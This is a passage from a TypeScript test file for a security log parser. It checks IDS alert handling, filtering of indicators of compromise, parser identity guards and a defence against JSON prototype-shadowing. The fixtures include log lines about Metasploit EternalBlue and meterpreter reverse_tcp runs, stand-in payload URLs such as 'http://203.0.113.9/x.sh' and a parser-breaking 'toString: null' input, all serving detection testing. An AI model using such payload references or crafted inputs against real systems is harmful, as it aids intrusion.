  ok(unescapeCefValue("rule\\=SQLi") === "rule=SQLi",
    `3ec: …and the CEF equals escape`);
  ok(unescapeCefValue("C:\\new\\temp") === "C:\\new\\temp",
    `3ec: …and leaves \\n and \\t alone, which are Windows paths far more often than they are control characters`);
}

// ── 3ed. Severity that is not on the pass-list, and alerts about a tool ─────
{
  // ── The severity pass-list ────────────────────────────────────────────────
  // Read from the shared function, because the point of the finding is that
  // four parsers each had to answer this question for themselves.
  for (const [w, want] of [["severe", "error"], ["disaster", "error"], ["blocker", "error"],
                           ["major", "warn"], ["important", "warn"], ["average", "warn"]] as Array<[string, string]>) {
    ok(normalizeLevel(w) === want,
      `3ed: normalizeLevel(${w}) is ${want}, not the default info (got ${normalizeLevel(w)})`);
    ok(normalizeLevel(w.toUpperCase()) === want, `3ed: …case-insensitively (${w.toUpperCase()})`);
  }
  // The bands that were already right must stay right — this widened a
  // pass-list, and a pass-list is where an over-broad alternative hides.
  for (const [w, want] of [["critical", "error"], ["high", "warn"], ["medium", "info"],
                           ["low", "info"], ["minor", "info"], ["debug", "debug"]] as Array<[string, string]>) {
    ok(normalizeLevel(w) === want, `3ed: normalizeLevel(${w}) still ${want} (got ${normalizeLevel(w)})`);
  }
  // `minor` staying at info is deliberate, not an oversight: X.733 has five
  // bands and this function has four. Pinned so it is a decision, not a drift.
  ok(normalizeLevel("minor") === "info",
    `3ed: minor is knowingly folded down to info (X.733's fifth band); see normalizeLevel`);

  // The cost of the gap, end to end: the same SonarQube finding at the same
  // severity graded two different ways by which transport it arrived on.
  const sqJson: any = parseLogLine(`{"key":"AY7xK2mQvZ3n5rT8pQwL","rule":"javasecurity:S3649","severity":"BLOCKER",`
    + `"component":"acme-payments:src/main/java/com/acme/payments/AccountDaoImpl.java","project":"acme-payments",`
    + `"line":142,"type":"VULNERABILITY","status":"OPEN"}`);
  const sqSys: any = parseLogLine("2026-08-01T10:00:00 host1 sonarqube: rule=javasecurity:S3649 severity=BLOCKER "
    + "component=acme-payments file=AccountDaoImpl.java line=142 type=VULNERABILITY status=OPEN");
  ok(sqJson?.level === "error" && sqSys?.level === "error",
    `3ed: a BLOCKER finding grades the same on both transports (json=${sqJson?.level} syslog=${sqSys?.level})`);

  // ── Suricata's syslog output is an IDS alert ──────────────────────────────
  // The corpus carries Snort fast.log and Suricata EVE JSON but no syslog-shipped
  // alert of either, which is why the tag test could name only `snort` and
  // require a PID without anything going red.
  const sur = (p: number, tag: string) =>
    `<129>Sep  9 10:12:03 ids-01 ${tag}: [1:2019401:5] ET TROJAN Possible Metasploit Payload Common Construct `
    + `Bind_API [Classification: A Network Trojan was Detected] [Priority: ${p}] {TCP} 203.0.113.9:4444 -> 10.4.2.15:51234`;
  for (const tag of ["suricata[2246]", "suricata", "snort[1234]", "snort"]) {
    const r: any = parseLogLine(sur(1, tag));
    ok(r?.parserUsed === "snort", `3ed: a ${tag} syslog alert is an IDS alert (got ${r?.parserUsed})`);
    ok(r?.category === "ids", `3ed: …filed under ids (got ${r?.category})`);
    ok(r?.application === "sid-1:2019401:5", `3ed: …keeping the signature id (got ${r?.application})`);
    ok(r?.sourceIp === "203.0.113.9" && r?.destinationIp === "10.4.2.15",
      `3ed: …and the flow it alerted on (${r?.sourceIp} -> ${r?.destinationIp})`);
  }
  // Priority is DESCENDING — 1 is the worst — and the level has to follow it.
  ok(parseLogLine(sur(1, "suricata"))?.level === "error", `3ed: Priority 1 is error`);
  ok(parseLogLine(sur(2, "suricata"))?.level === "warn", `3ed: Priority 2 is warn`);
  ok(parseLogLine(sur(3, "suricata"))?.level === "info", `3ed: Priority 3 is info`);

  // ── An alert ABOUT a tool is not that tool's log ───────────────────────────
  // Checked by calling each parser directly. Through parseLogLine the snort fix
  // above claims these lines first, so dispatch order would hide the guard —
  // which is exactly how it survived.
  ok(parseMetasploit(sur(1, "suricata")) === null,
    `3ed: an ET signature naming Metasploit is not a Metasploit record`);
  ok(parseNmapText(sur(1, "suricata").replace("Possible Metasploit Payload Common Construct Bind_API",
      "Nmap Scripting Engine User-Agent")) === null,
    `3ed: …nor is one naming Nmap an Nmap scan`);
  ok(parseNikto(sur(1, "suricata").replace("Possible Metasploit Payload Common Construct Bind_API",
      "Nikto Web App Scan")) === null,
    `3ed: …nor is one naming Nikto a Nikto scan`);
  // The real product logs must still parse — this narrowed three guards.
  ok(parseMetasploit("<134>Sep  9 10:20:00 pentest-01 msfconsole: module=exploit/windows/smb/ms17_010_eternalblue "
      + "RHOSTS=10.4.2.15 payload=windows/x64/meterpreter/reverse_tcp result=success") !== null,
    `3ed: …while a real Metasploit console line still parses`);
  ok(parseNmapText("Nmap scan report for 10.4.2.15") !== null,
    `3ed: …and a real Nmap scan report`);
  ok(parseNikto("+ OSVDB-3268: /admin/: Directory indexing found.") !== null,
    `3ed: …and a real Nikto finding`);

  // ── A guard that matched the month ────────────────────────────────────────
  // `sep\b` was case-insensitive, so `Sep  9` satisfied it. Checked at the
  // function, because the dispatch pre-filter never carried the `sep`
  // alternative — end to end nothing was misrouted, which is why it survived.
  ok(parseSymantecEP("<134>Sep  9 10:12:03 web-01 nginx: 10.0.0.1 - - "
      + `[09/Sep/2026:10:12:03 +0000] "GET / HTTP/1.1" 200 12`) === null,
    `3ed: an nginx access line dated September is not a Symantec record`);
  ok(parseSymantecEP("<134>Sep  9 10:12:03 host sshd[42]: Accepted password for jdoe from 10.0.0.1 port 5 ssh2") === null,
    `3ed: …nor is an sshd logon dated September`);
  ok(parseSymantecEP("<51>Sep  9 10:12:03 sepm01 SymantecServer: Site: MainSite, Server: SEPM02, "
      + "Category: Device Control, Blocked") !== null,
    `3ed: …while a real SymantecServer line still parses in September`);
  ok(parseSymantecEP("<51>Aug  9 10:12:03 ep01 SEP client: Risk name: Trojan.Gen.2, Action: Quarantine") !== null,
    `3ed: …and the SEP product abbreviation still counts`);
}

// ── 3ee. Things in the indicator column that are not indicators ─────────────
// `iocs` is persisted, searched, pivoted on and matched against threat intel, so
// an entry that is not an observable is worse than a missing one: it looks like a
// lead and can never match. Four kinds were going out with the real ones.
{
  // ── The URL sanitiser, read directly ──────────────────────────────────────
  // A schema/namespace URI is the FORMAT's vocabulary, not something contacted.
  // `schemas.microsoft.com/win/2004/08/events/event` is on every Windows EVTX
  // XML record and the xmlsoap claim URIs on every SAML assertion, so this is
  // one indicator attached to every Windows event and every federated logon in
  // an estate. pack01's scheduled-task reader already declines to sweep its blob
  // for exactly this reason; the judgement now lives where every caller gets it.
  for (const u of [
    "http://schemas.microsoft.com/win/2004/08/events/event",
    "http://schemas.xmlsoap.org/ws/2005/05/identity/claims/name",
    "http://www.w3.org/2001/XMLSchema",
  ]) ok(_iocUrl(u) === undefined, `3ee: a namespace URI is not an indicator (${u.slice(0, 52)})`);

  // A loopback or RFC1918 URL describes this estate's own plumbing. It cannot be
  // matched against any feed and cannot be shared.
  for (const u of [
    "http://127.0.0.1:8080/app", "http://10.4.2.19:8080/v1/orders",
    "http://192.168.1.10/admin", "http://172.16.4.9/x", "http://169.254.169.254/latest/meta-data",
    "http://localhost:3000/health", "http://[::1]:8080/",
  ]) ok(_iocUrl(u) === undefined, `3ee: a private/loopback URL is not an indicator (${u})`);
  // …and a public host at the same shape still is.
  for (const u of ["http://203.0.113.9/x.sh", "https://malware-cdn.example.net/payload.js",
                   "http://11.0.0.1/x", "http://172.32.0.1/x"])
    ok(_iocUrl(u) === u, `3ee: …while a routable URL survives (${u})`);

  // `_IOC_URL` stops at whitespace, so a URL written inside prose keeps the
  // closing character. `https://snyk.io)` is not a URL anyone can fetch.
  ok(_iocUrl("https://snyk.io)") === "https://snyk.io", `3ee: a trailing paren is trimmed`);
  ok(_iocUrl("http://www.google.com/bot.html)") === "http://www.google.com/bot.html",
    `3ee: …including the one a Googlebot User-Agent leaves behind`);
  ok(_iocUrl("http://10.20.30.52:8080/health:") === undefined, `3ee: …and trimming does not rescue a private host`);
  ok(_iocUrl("https://example.com/a.php?x=1,") === "https://example.com/a.php?x=1", `3ee: a trailing comma is trimmed`);
  // Only when it cannot be part of the URL: a genuinely parenthesised path keeps
  // its bracket, which is why the trim is conditional on the opening one.
  ok(_iocUrl("https://en.wikipedia.org/wiki/Foo_(bar)") === "https://en.wikipedia.org/wiki/Foo_(bar)",
    `3ee: …but a balanced parenthesis in the path is left alone`);
  ok(_iocUrl("ftp://host/x") === undefined && _iocUrl("not a url") === undefined && _iocUrl(42) === undefined,
    `3ee: a non-http string is not a URL indicator`);

  // ── Through the shared extractor, and end to end ──────────────────────────
  const swept = _extractIOCsFromMessage(
    "Token issued for jdoe claim=http://schemas.xmlsoap.org/ws/2005/05/identity/claims/name "
    + "upstream=http://127.0.0.1:8080/app payload=http://203.0.113.9/x.sh see https://snyk.io)") ?? [];
  ok(swept.includes("url:http://203.0.113.9/x.sh"), `3ee: the sweep keeps the observable (${JSON.stringify(swept)})`);
  ok(swept.includes("url:https://snyk.io"), `3ee: …and the trimmed advisory link`);
  ok(!swept.some(s => /schemas\.xmlsoap|127\.0\.0\.1/.test(s)), `3ee: …and drops the namespace and the loopback`);

  const adfs: any = parseLogLine("<134>Aug  8 14:22:31 adfs01 AD FS Auditing: Token issued. "
    + "Claim: http://schemas.microsoft.com/ws/2006/05/identitymodel/tokens/UserName, "
    + "User: CORP\\jdoe, RelyingParty: https://app.example.com/saml, IP: 203.0.113.5");
  ok(!(adfs?.iocs ?? []).some((s: string) => s.includes("schemas.microsoft.com")),
    `3ee: an ADFS token issuance publishes no namespace indicator (${JSON.stringify(adfs?.iocs)})`);

  // ── A mailbox that cannot be delivered to ─────────────────────────────────
  // _IOC_EMAIL matches a Kerberos principal (`user@REALM`) as readily as an
  // address, so an identity out of this estate's own directory was being filed
  // as a threat indicator.
  const krb = _extractIOCsFromMessage(
    "krb5kdc: AS_REQ ISSUE authtime 1754654551 etypes {18} jdoe@CORP.LOCAL for krbtgt/CORP.LOCAL@CORP.LOCAL") ?? [];
  ok(!krb.some(s => s.startsWith("email:")), `3ee: a Kerberos principal is not an email indicator (${JSON.stringify(krb)})`);
  const pam = _extractIOCsFromMessage(
    "wallix bastion session opened target=root@db01.internal by jdoe protocol=SSH duration=812s") ?? [];
  ok(!pam.some(s => s.startsWith("email:")), `3ee: nor is a service account at a .internal host`);
  // A real external address still is — including the documentation domains the
  // fixtures use as stand-ins, which is why they are deliberately not filtered.
  const mail = _extractIOCsFromMessage(
    "postfix/smtpd: NOQUEUE: reject: RCPT from unknown[203.0.113.9]: from=<billing@vendor-invoices.example> "
    + "to=<ap-clerk@acme.example> proto=ESMTP") ?? [];
  ok(mail.includes("email:billing@vendor-invoices.example") && mail.includes("email:ap-clerk@acme.example"),
    `3ee: …while real addresses survive (${JSON.stringify(mail)})`);

  // ── The vendor's own console is not the threat ────────────────────────────
  // Proofpoint TAP's `threatUrl` is a deep link into the TAP Dashboard on the
  // documented threatsInfoMap[] shape, and the malicious link itself on the
  // flatter per-message shape. Reading the field name gets one of the two wrong
  // either way, so the host decides.
  // Asserted against parseProofpointTAPJson itself. Routed through parseLogLine
  // a hand-built object reaches the OTHER Proofpoint parser (`proofpoint`, the
  // syslog one) and the assertion passes without ever running this code — which
  // is how a first draft of this gate stayed green through the revert.
  const ppConsole: any = parseProofpointTAPJson({
    messageTime: "2026-08-07T16:45:20Z", sender: "attacker@evil.example",
    recipient: ["amcguire@acme.example"], GUID: "a1b2c3d4-e5f6-4708-91aa-0b1c2d3e4f50",
    threatsInfoMap: [{ classification: "malware", threatType: "attachment",
      threat: "3d2f8b0c9a1e4d5f6789abcdef0123456789abcdef0123456789abcdef012345",
      threatUrl: "https://threatinsight.proofpoint.com/#/71165/threat/u/3d2f8b0c9a1e4d5f6789abcdef0123456789abcdef0123456789abcdef012345" }],
  });
  ok(ppConsole !== null, `3ee: the TAP per-message shape parses`);
  ok(!(ppConsole?.iocs ?? []).some((s: string) => s.includes("proofpoint.com")),
    `3ee: a TAP dashboard link is not the threat (${JSON.stringify(ppConsole?.iocs)})`);
  ok((ppConsole?.iocs ?? []).includes("sha256:3d2f8b0c9a1e4d5f6789abcdef0123456789abcdef0123456789abcdef012345"),
    `3ee: …while the attachment hash it describes is kept`);
  // The other shape, where the same key holds the link that was clicked.
  const ppUrl: any = parseProofpointTAPJson({
    messageTime: "2026-08-10T14:22:31Z", sender: "billing@vendor-invoices.example",
    recipient: ["amcguire@acme.example"], GUID: "b2c3d4e5-f607-4819-a2bb-1c2d3e4f5061",
    threatID: "9f3c1b2d", threatStatus: "active",
    threatType: "url", threatUrl: "http://invoice-payments-secure.example/login",
  });
  ok((ppUrl?.iocs ?? []).includes("url:http://invoice-payments-secure.example/login"),
    `3ee: …and a URL threat still publishes the link (${JSON.stringify(ppUrl?.iocs)})`);
}

// ── 3ef. Identity guards that named no identity ─────────────────────────────
// Four parsers whose guard tested a SHAPE that many vendors share, so only
// dispatch order stood between them and another vendor's record. Asserted by
// calling each parser directly: through parseLogLine the right parser wins
// first, which is exactly why these survived.
{
  // ── auth.log is a set of daemons, not a vendor ────────────────────────────
  // The guard was the RFC-3164 shape and nothing else — that is EVERY BSD
  // syslog line. Measured by calling it directly over the corpus: 157 records
  // belonging to another vendor accepted, carrying 93 distinct program tags,
  // against the 15 it legitimately wins (tags sshd/sudo/CRON/systemd). The set
  // it should have tested was already declared in the same file, five lines
  // above it, for this exact question on behalf of parseSyslog3164.
  for (const [tag, body] of [
    ["kernel", "[12345.678] TCP: request_sock_TCP: Possible SYN flooding on port 443"],
    ["postfix/smtpd", "NOQUEUE: reject: RCPT from unknown[203.0.113.9]: 554 5.7.1 Access denied"],
    ["slapd", "conn=1042 op=2 SEARCH RESULT tag=101 err=0 nentries=1"],
    ["RT_FLOW", "RT_FLOW_SESSION_DENY: session denied 203.0.113.9/51234->10.0.0.8/22 junos-ssh"],
    ["named", "client 10.0.0.5#51234: query: evil.example IN A + (10.0.0.53)"],
    ["filterlog", "5,,,1000000103,igb0,match,block,in,4,0x0,,63,0,0,DF,6,tcp,60,203.0.113.9,10.0.0.8"],
    ["haproxy", "10.0.0.5:51234 [09/Sep/2026:10:12:03.123] fe be/srv1 0/0/1/2/3 200 1234 - - ---- 1/1/0/0/0"],
    ["dhcpd", "DHCPACK on 10.0.0.55 to 00:11:22:33:44:55 (laptop-7) via eth0"],
  ] as Array<[string, string]>) {
    ok(parseAuthLog(`Sep  9 10:12:03 host-01 ${tag}[42]: ${body}`) === null,
      `3ef: a ${tag} line is not a Linux auth record`);
  }
  // The daemons that DO write auth.log must still parse — this narrowed the
  // single broadest guard in the tree, so the keep-side matters more than usual.
  for (const [tag, body] of [
    ["sshd", "Accepted publickey for jsmith from 198.51.100.23 port 51234 ssh2: RSA SHA256:abcd"],
    ["sshd", "Failed password for invalid user postgres from 203.0.113.99 port 55123 ssh2"],
    ["sshd", "pam_unix(sshd:session): session opened for user jsmith(uid=1001) by (uid=0)"],
    ["sudo", "  jsmith : TTY=pts/0 ; PWD=/home/jsmith ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx"],
    ["CRON", "(root) CMD (/usr/local/bin/backup.sh >> /var/log/backup.log 2>&1)"],
    ["su", "pam_unix(su:session): session opened for user root by jsmith(uid=1001)"],
    ["systemd-logind", "New session 42 of user jsmith."],
  ] as Array<[string, string]>) {
    ok(parseAuthLog(`Sep  9 10:12:03 host-01 ${tag}[42]: ${body}`) !== null,
      `3ef: …while a real ${tag} auth line still parses`);
  }
  // `systemd` is the tag on every service-lifecycle message on the host, so it
  // is admitted only with session vocabulary — the thing that makes such a line
  // an auth record at all.
  ok(parseAuthLog("Oct 15 14:22:31 web01 systemd[1]: Started Session 42 of user root.") !== null,
    `3ef: a systemd SESSION line is an auth record`);
  ok(parseAuthLog("Oct 15 14:30:15 web01 systemd[1]: myapp.service: Main process exited, code=exited, status=1/FAILURE") === null,
    `3ef: …while a systemd service-exit line is not`);

  // ── A generic key is not an identity ──────────────────────────────────────
  // `threat_type`, `uid` and `threat_id` name no product. Each of these three
  // claimed records belonging to other vendors and won none of its own.
  ok(parseIntSightsJson(JSON.stringify({ threat_type: "Malware", indicator: "evil.example",
      confidence: 90, tags: ["qakbot"] })) === null,
    `3ef: a bare threat_type is not an IntSights record`);
  ok(parseIntSightsJson(JSON.stringify({ intsights_alert_id: "IS-88213", threat_type: "Phishing",
      severity: "High" })) !== null,
    `3ef: …while a named IntSights alert still parses`);
  ok(parseCorelightB226Json(JSON.stringify({ event: "session.start", uid: "4e9f2a10-77aa-4c2e-9d3b",
      code: "T2000I", user: "alice", login: "root" })) === null,
    `3ef: a Teleport audit event's uid is not a Corelight record`);
  ok(parseCorelightB226Json(JSON.stringify({ _path: "conn", uid: "CwLBn3xyz",
      id: { orig_h: "10.0.0.5", resp_h: "203.0.113.9" } })) !== null,
    `3ef: …while a Zeek conn record still parses`);
  ok(parseIriusRiskJson(JSON.stringify({ threat_id: "T-88123", attack_type: "phishing",
      recipient: "user@corp.com" })) === null,
    `3ef: a bare threat_id is not an IriusRisk record`);
  ok(parseIriusRiskJson(JSON.stringify({ iriusrisk_event: "countermeasure.updated",
      threat_id: "T-1", severity: "high" })) !== null,
    `3ef: …while a named IriusRisk event still parses`);

  // ── The generic syslog fallback could not raise a warning ─────────────────
  // `level` was hardcoded `info` in the branch that carries every un-vendored
  // daemon, so `operation failed: disk error` arrived below the alerting floor —
  // while the Go firehose graded the same line `error` from its own inferLevel.
  ok(inferLevelFromText("operation failed: disk error") === "error", `3ef: an error body is error`);
  ok(inferLevelFromText("disk warning: 90% full") === "warn", `3ef: a warning body is warn`);
  ok(inferLevelFromText("Failed password for jdoe from 10.0.0.5") === "warn", `3ef: a failed credential is warn`);
  ok(inferLevelFromText("backup completed in 42s") === "info", `3ef: an ordinary body stays info`);
  // Verified against the Go function itself: FAILURE is deliberately NOT in its
  // error vocabulary — the words are ones that state a severity, not ones that
  // describe an outcome — so this stays info in both lanes.
  ok(inferLevelFromText("myapp.service: Main process exited, code=exited, status=1/FAILURE") === "info",
    `3ef: …and an outcome word is not a severity word (parity with Go inferLevel)`);
  const bsdErr: any = parseLogLine("Sep  9 10:12:03 host-01 backupd[91]: operation failed: disk error");
  ok(bsdErr?.parserUsed === "syslog3164-bsd" && bsdErr?.level === "error",
    `3ef: the BSD-syslog fallback grades it (got ${bsdErr?.parserUsed}/${bsdErr?.level})`);
  const bsdOk: any = parseLogLine("Sep  9 10:12:03 host-01 backupd[91]: backup completed in 42s");
  ok(bsdOk?.parserUsed === "syslog3164-bsd" && bsdOk?.level === "info",
    `3ef: …and leaves an ordinary line alone (got ${bsdOk?.parserUsed}/${bsdOk?.level})`);

  // ── A guard that matched the month, again — and this one reaches ──────────
  // `SEP\b` under /i matches `Sep`. The same defect was closed in parseSymantecEP
  // last round, where a dispatch pre-filter contained it; this one has no
  // pre-filter above it, so it DOES reproduce end to end. Measured over the
  // corpus: 75 of the 302 records naming another month are claimed here once
  // re-dated to September, taken from Proofpoint, CyberArk, Cisco ASA, ESET,
  // Cofense, Windows Defender and others — and the message is composed from this
  // parser's template, so each then asserts a risk verdict no device wrote.
  // These two lines were found by this gate's OWN new BSD-syslog assertions
  // failing on an unreverted tree.
  for (const l of [
    "Sep  9 10:12:03 host-01 backupd[91]: operation failed: disk error",
    `Sep  9 10:12:03 web-01 nginx: 10.0.0.1 - - [09/Sep/2026:10:12:03 +0000] "GET / HTTP/1.1" 200 12`,
    "Sep 15 03:00:01 db-02 postgres[441]: checkpoint complete: wrote 812 buffers",
    "Sep  9 10:12:03 fw-01 strongswan: IKE_SA rekeyed with peer 203.0.113.9",
  ]) {
    ok(parseSymantecSEP(l) === null, `3ef: a September date is not a Symantec SEP record (${l.slice(22, 60)})`);
    ok(String(parseLogLine(l)?.parserUsed) !== "symantec-sep",
      `3ef: …and the chain does not file it as one (got ${parseLogLine(l)?.parserUsed})`);
  }
  // The product still parses, in September as in any other month.
  for (const l of [
    "Aug 12 10:00:00 sep01 SEP client: Risk name: Trojan.Gen.2, File: C:\\Temp\\a.exe, Action: Quarantine, Computer: WS-7",
    "Sep 12 10:00:00 sep01 SEP client: Risk name: Trojan.Gen.2, Action: Quarantine, Computer: WS-7",
    "Sep 12 10:00:00 sep01 Symantec Endpoint Protection: Risk name: Trojan.Gen.2, Action: Quarantine, Computer: WS-7",
  ]) ok(parseSymantecSEP(l) !== null, `3ef: …while a real SEP record still parses (${l.slice(0, 34)})`);
}

// ── 3eg. One JSON field that made a record lose its vendor ──────────────────
// `{"toString": null}` is ordinary, valid JSON. JSON.parse hands it back as an
// own data property that SHADOWS Object.prototype.toString, so ANY coercion of
// that object throws — and parsers coerce constantly. 724 of the 848
// object-taking parsers throw on it, and because everything after the
// dispatcher's JSON.parse runs inside ONE try, the throw aborts the whole JSON
// chain and the record lands in generic `json`.
{
  // ── The restoration itself ────────────────────────────────────────────────
  const poisoned = () => _restorePrimitiveCoercion(
    JSON.parse('{"a":1,"toString":null,"nested":{"valueOf":"x","b":2}}'),
    '{"a":1,"toString":null,"nested":{"valueOf":"x","b":2}}');
  const p = poisoned();
  ok(String(p) === "[object Object]", `3eg: a shadowed toString no longer breaks coercion`);
  ok(`${p.nested}` === "[object Object]", `3eg: …at any depth`);
  // The data is KEPT — the shadowing property is still readable, which matters
  // because a parser may legitimately want the value under that key.
  ok(p.toString === null && p.nested.valueOf === "x", `3eg: …and the logged values are untouched`);
  ok(p.a === 1 && p.nested.b === 2, `3eg: …along with everything around them`);
  // Nothing about the object's shape changes: Symbol.toPrimitive is not
  // expressible in JSON, so it cannot collide with a logged key, and it is
  // non-enumerable.
  ok(JSON.stringify(p) === '{"a":1,"toString":null,"nested":{"valueOf":"x","b":2}}',
    `3eg: …and the object still round-trips through JSON.stringify`);
  ok(Object.keys(p).join(",") === "a,toString,nested", `3eg: …with its own keys unchanged`);
  // An ordinary record is not walked at all — the raw text is tested first.
  const plain = _restorePrimitiveCoercion(JSON.parse('{"a":1}'), '{"a":1}');
  ok(plain.a === 1 && (Symbol.toPrimitive in plain) === false,
    `3eg: an ordinary record is left exactly as parsed`);
  // Arrays and self-referencing structures must not trip the walk.
  const arr = _restorePrimitiveCoercion(JSON.parse('[{"toString":null}]'), '[{"toString":null}]');
  ok(String(arr[0]) === "[object Object]", `3eg: …and an array element is reached`);

  // ── End to end, on fields that are NOT the parser's identity ──────────────
  // This is what makes it a defect rather than a guard declining: poisoning a
  // TIMESTAMP or a PORT cost the record its vendor.
  const cases: Array<[string, string, any]> = [
    ["okta", "published", { published: "2026-09-09T10:12:03Z", eventType: "user.session.start",
      actor: { alternateId: "jdoe@corp.example" }, client: { ipAddress: "203.0.113.9" },
      outcome: { result: "FAILURE" }, displayMessage: "Max sign in attempts exceeded" }],
    ["cloudtrail", "eventTime", { eventTime: "2026-09-09T10:12:03Z", eventSource: "s3.amazonaws.com",
      eventName: "GetObject", awsRegion: "us-east-1", sourceIPAddress: "203.0.113.9",
      userIdentity: { type: "IAMUser", userName: "jdoe" }, eventVersion: "1.08" }],
    ["suricata", "dest_port", { timestamp: "2026-09-09T10:12:03.123456+0000", event_type: "alert",
      src_ip: "203.0.113.9", src_port: 51234, dest_ip: "10.0.0.8", dest_port: 445, proto: "TCP",
      alert: { signature: "ET TROJAN Observed", severity: 1, signature_id: 2019401 } }],
  ];
  for (const [expect, key, rec] of cases) {
    const clean: any = parseLogLine(JSON.stringify(rec));
    ok(String(clean?.parserUsed) === expect,
      `3eg: the clean ${expect} record routes to ${expect} (got ${clean?.parserUsed})`);
    const hit: any = parseLogLine(JSON.stringify({ ...rec, [key]: { toString: null } }));
    ok(String(hit?.parserUsed) === expect,
      `3eg: …and still does with a poisoned ${key} (got ${hit?.parserUsed})`);
    // The columns detection reads must survive too, not just the routing.
    ok(String(hit?.source) === String(clean?.source) && String(hit?.sourceIp) === String(clean?.sourceIp),
      `3eg: …keeping source and sourceIp (${hit?.source}/${hit?.sourceIp})`);
  }

  // A field no parser reads must not take the record down either.
  const spare: any = parseLogLine(JSON.stringify({
    eventTime: "2026-09-09T10:12:03Z", eventSource: "s3.amazonaws.com", eventName: "GetObject",
    awsRegion: "us-east-1", sourceIPAddress: "203.0.113.9", eventVersion: "1.08",
    userIdentity: { type: "IAMUser", userName: "jdoe" },
    someVendorExtraField: { toString: null },
  }));
  ok(String(spare?.parserUsed) === "cloudtrail",
    `3eg: an unrelated poisoned field does not cost the vendor (got ${spare?.parserUsed})`);
}

// ── 3eh. A positional column trusted by index, and indicators suppressed ────
{
  // ── PAN-OS column 31 ──────────────────────────────────────────────────────
  // The parser's own note says each of these late columns is "VALIDATED before
  // it is used rather than trusted by index alone: if a firmware revision shifts
  // the layout, the field is omitted instead of being labelled as something it
  // is not." `severity` is checked against PAN-OS's five words and `threatid`
  // against being a bare number — and `misc`, the URL/filename column, was not
  // checked at all. Column 31 is `misc` on THREAT/WILDFIRE but a byte count on
  // TRAFFIC, so a TRAFFIC record put `8452` into fields.requestUrl and into the
  // message as `uri=8452`. Nine corpus records carried a non-URL there.
  const panTraffic = "Jul  2 10:15:42 PA-3220 1,2026/07/02 10:15:42,013201001234,TRAFFIC,end,2561,"
    + "2026/07/02 10:15:42,192.168.10.55,203.0.113.20,10.0.0.1,203.0.113.20,Allow-Web,,,ssl,vsys1,"
    + "Trust,Untrust,ae1.10,ae2,Log-Forwarding,2026/07/02 10:15:42,105432,1,52344,443,45231,443,"
    + "0x400000,tcp,allow,8452,4123,4329,42,2026/07/02 10:14:20,15,computer-and-internet-info,0,"
    + "7233992456,0x0,192.168.0.0-192.168.255.255,United States,0,21,21,tcp-fin,0,0,0,0,,PA-3220,from-policy";
  const t: any = parseLogLine(panTraffic);
  ok(String(t?.parserUsed) === "paloalto", `3eh: the TRAFFIC record still parses (got ${t?.parserUsed})`);
  ok(t?.fields?.requestUrl === undefined,
    `3eh: a byte count from a TRAFFIC record is not a requestUrl (got ${JSON.stringify(t?.fields?.requestUrl)})`);
  ok(!/uri=8452/.test(String(t?.message)),
    `3eh: …and does not reach the message as a uri (${JSON.stringify(String(t?.message).slice(0, 90))})`);

  // A URL in that column is still read — this validated a field, it did not
  // disable it. PAN-OS writes the URL without a scheme.
  const panUrl = "<14>Jul 02 14:24:05 PA-3220 1,2026/07/02 14:24:05,013201001234,THREAT,url,2561,"
    + "2026/07/02 14:24:05,10.20.30.40,151.101.1.69,10.0.0.1,151.101.1.69,Allow-Web,,,web-browsing,"
    + "vsys1,trust,untrust,ethernet1/2,ethernet1/1,Log-Forwarding,2026/07/02 14:24:05,98765,1,51234,"
    + "443,0,0,0x400000,tcp,block-url,\"malware-site.example.com/payload.exe\",(9999),malware,"
    + "informational,client-to-server,112233,0x0,United States,10.0.0.0-10.255.255.255,0";
  const u: any = parseLogLine(panUrl);
  ok(String(u?.fields?.requestUrl ?? "").includes("malware-site.example.com/payload.exe"),
    `3eh: a real URL in misc still reaches requestUrl (got ${JSON.stringify(u?.fields?.requestUrl)})`);

  // On a WILDFIRE verdict the same column is the FILE that was submitted, and a
  // file name is not a URL that was requested — it has its own column.
  const panWf = "Jul  2 10:46:33 PA-3220 1,2026/07/02 10:46:33,013201001234,THREAT,wildfire,2561,"
    + "2026/07/02 10:46:33,10.0.0.90,203.0.113.150,10.0.0.1,203.0.113.150,Allow-Web,bwilson,,"
    + "web-browsing,vsys1,Trust,Untrust,ae1.10,ae2,Log-Forwarding,2026/07/02 10:46:33,106400,1,"
    + "52999,80,45300,80,0x400000,tcp,allow,\"invoice.exe\",Windows Executable(52020),any,"
    + "informational,client-to-server,7233993400,0x0,United States,192.168.0.0-192.168.255.255,0,,"
    + "0,malicious,,,,,,,,0,0,0,0,0,,PA-3220,,,,,0,,0,,N/A,malware,AppThreat-8790-8324,0x0";
  const w: any = parseLogLine(panWf);
  ok(String(w?.fields?.fileName ?? "").includes("invoice.exe"),
    `3eh: a WILDFIRE file name goes to fileName (got ${JSON.stringify(w?.fields?.fileName)})`);
  ok(!String(w?.fields?.requestUrl ?? "").includes("invoice.exe"),
    `3eh: …and not to requestUrl (got ${JSON.stringify(w?.fields?.requestUrl)})`);

  // ── A parser publishing one indicator suppressed the sweep ────────────────
  // `if (result.iocs == null)` meant any parser-published indicator turned the
  // post-parse sweep off completely. Six vulnerability scanners publish the
  // package hash, so the CVE — the indicator on a vulnerability finding — was
  // dropped.
  const trivy: any = parseLogLine(JSON.stringify({
    SchemaVersion: 2, ArtifactName: "acme/payments-api:1.4.2", ArtifactType: "container_image",
    Results: [{ Target: "acme/payments-api:1.4.2 (debian 12.5)", Class: "os-pkgs", Type: "debian",
      Vulnerabilities: [{ VulnerabilityID: "CVE-2024-2961", PkgName: "libc6",
        InstalledVersion: "2.36-9+deb12u4", Severity: "HIGH",
        Title: "glibc: iconv buffer overflow",
        Digest: "sha256:4f1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8" }] }],
  }));
  const tIocs = (trivy?.iocs ?? []).map(String);
  ok(tIocs.some((s: string) => s === "cve:CVE-2024-2961"),
    `3eh: a scanner's CVE survives alongside the hash it publishes (${JSON.stringify(tIocs)})`);

  // …and a SharePoint sharing event keeps both the document that left and the
  // actor the sweep finds.
  const sp: any = parseLogLine(JSON.stringify({
    CreationTime: "2026-07-21T09:45:33", Id: "e5f6a7b8-c9d0-1e2f-3a4b-5c6d7e8f9012",
    Operation: "AnonymousLinkCreated", RecordType: 14, UserId: "jdoe@example.com",
    Workload: "SharePoint", ClientIP: "203.0.113.55",
    ObjectId: "https://example.sharepoint.com/sites/finance/Shared Documents/Q3-Forecast.xlsx",
    SiteUrl: "https://example.sharepoint.com/sites/finance", SourceFileName: "Q3-Forecast.xlsx",
  }));
